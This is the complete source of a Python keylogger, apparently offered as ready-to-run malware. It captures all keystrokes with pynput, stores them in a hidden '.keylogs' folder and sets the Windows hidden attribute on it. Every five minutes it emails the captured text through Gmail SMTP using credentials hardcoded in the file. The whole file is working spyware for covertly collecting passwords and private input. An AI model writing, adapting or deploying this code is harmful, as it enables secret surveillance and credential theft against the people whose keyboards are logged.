#!/usr/bin/env python3

import os
import smtplib
import threading
import time
from datetime import datetime
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from pynput.keyboard import Key, Listener


class SimpleKeylogger:
    def __init__(self, email, password, send_interval=300):
        """Initialize keylogger with email credentials"""
        self.email = email
        self.password = password
        self.send_interval = send_interval
        self.log = ""
        self.start_time = datetime.now()

        # Create log directory
        self.log_dir = self.create_log_directory()
        self.log_file = os.path.join(self.log_dir, "keylog.txt")

    def create_log_directory(self):
        """Create hidden directory for logs"""
        if os.name == 'nt':  # Windows
            log_path = os.path.join(os.environ['APPDATA'], '.keylogs')
        else:  # Linux/Mac
            log_path = os.path.expanduser('~/.keylogs')

        os.makedirs(log_path, exist_ok=True)

        # Hide directory on Windows
        if os.name == 'nt':
            os.system(f'attrib +h "{log_path}"')

        return log_path

    def process_key(self, key):
        """Convert key to readable string"""
        try:
            # Regular keys
            return key.char
        except AttributeError:
            # Special keys
            key_map = {
                Key.space: ' ',
                Key.enter: '\n',
                Key.tab: '[TAB]',
                Key.backspace: '[BACK]',
                Key.shift: '',
                Key.ctrl_l: '',
                Key.ctrl_r: '',
                Key.alt_l: '',
                Key.alt_r: '',
            }
            return key_map.get(key, f'[{str(key).replace("Key.", "")}]')

    def on_press(self, key):
        """Handle key press event"""
        key_data = self.process_key(key)
        self.log += key_data

        # Save to file every 50 characters
        if len(self.log) >= 50:
            self.save_log()

    def save_log(self):
        """Save logged keys to file"""
        try:
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(self.log)
            self.log = ""
        except Exception as e:
            print(f"[!] Error saving log: {e}")

    def create_report(self):
        """create email report"""
        try:
            with open(self.log_file, 'r', encoding='utf-8') as f:
                content = f.read()
        except:
            content = "No logs available"

        report = f"""
{'=' * 60}
KEYLOGGER REPORT
{'=' * 60}

Start Time: {self.start_time}
Report Time: {datetime.now()}
Duration: {datetime.now() - self.start_time}

Captured Keystrokes:
{'-' * 60}
{content[-2000:]}  

{'=' * 60}
        """
        return report

    def send_email(self):
        """Send report with email"""
        try:
            msg = MIMEMultipart()
            msg['From'] = self.email
            msg['To'] = self.email
            msg['Subject'] = f"Keylogger Report - {datetime.now().strftime('%Y-%m-%d %H:%M')}"

            # Add report
            report = self.create_report()
            msg.attach(MIMEText(report, 'plain'))

            # Send via Gmail
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(self.email, self.password)
            server.send_message(msg)
            server.quit()

            print(f"[✓] Report sent at {datetime.now().strftime('%H:%M:%S')}")
        except Exception as e:
            print(f"[!] Email error: {e}")

    def report_thread(self):
        """Send periodic reports"""
        while True:
            time.sleep(self.send_interval)
            self.save_log()  # Save any pending logs
            self.send_email()

    def start(self):
        """Start keylogger"""
        print("\n" + "=" * 60)
        print("SIMPLE KEYLOGGER")
        print("=" * 60)
        print(f"Started: {self.start_time.strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"Log file: {self.log_file}")
        print(f"Email reports every {self.send_interval // 60} minutes")
        print("Press Ctrl+C to stop")
        print("=" * 60 + "\n")

        # Start email reporting thread
        email_thread = threading.Thread(target=self.report_thread, daemon=True)
        email_thread.start()

        # Start keyboard listener
        try:
            with Listener(on_press=self.on_press) as listener:
                listener.join()
        except KeyboardInterrupt:
            print("\n[*] Stopping keylogger...")
            self.save_log()
            print("[✓] Logs saved. Goodbye!")




EMAIL = "somnath@gmail.com"
PASSWORD = "password"
INTERVAL = 300



if __name__ == "__main__":
    keylogger = SimpleKeylogger(EMAIL, PASSWORD, INTERVAL)
    keylogger.start()
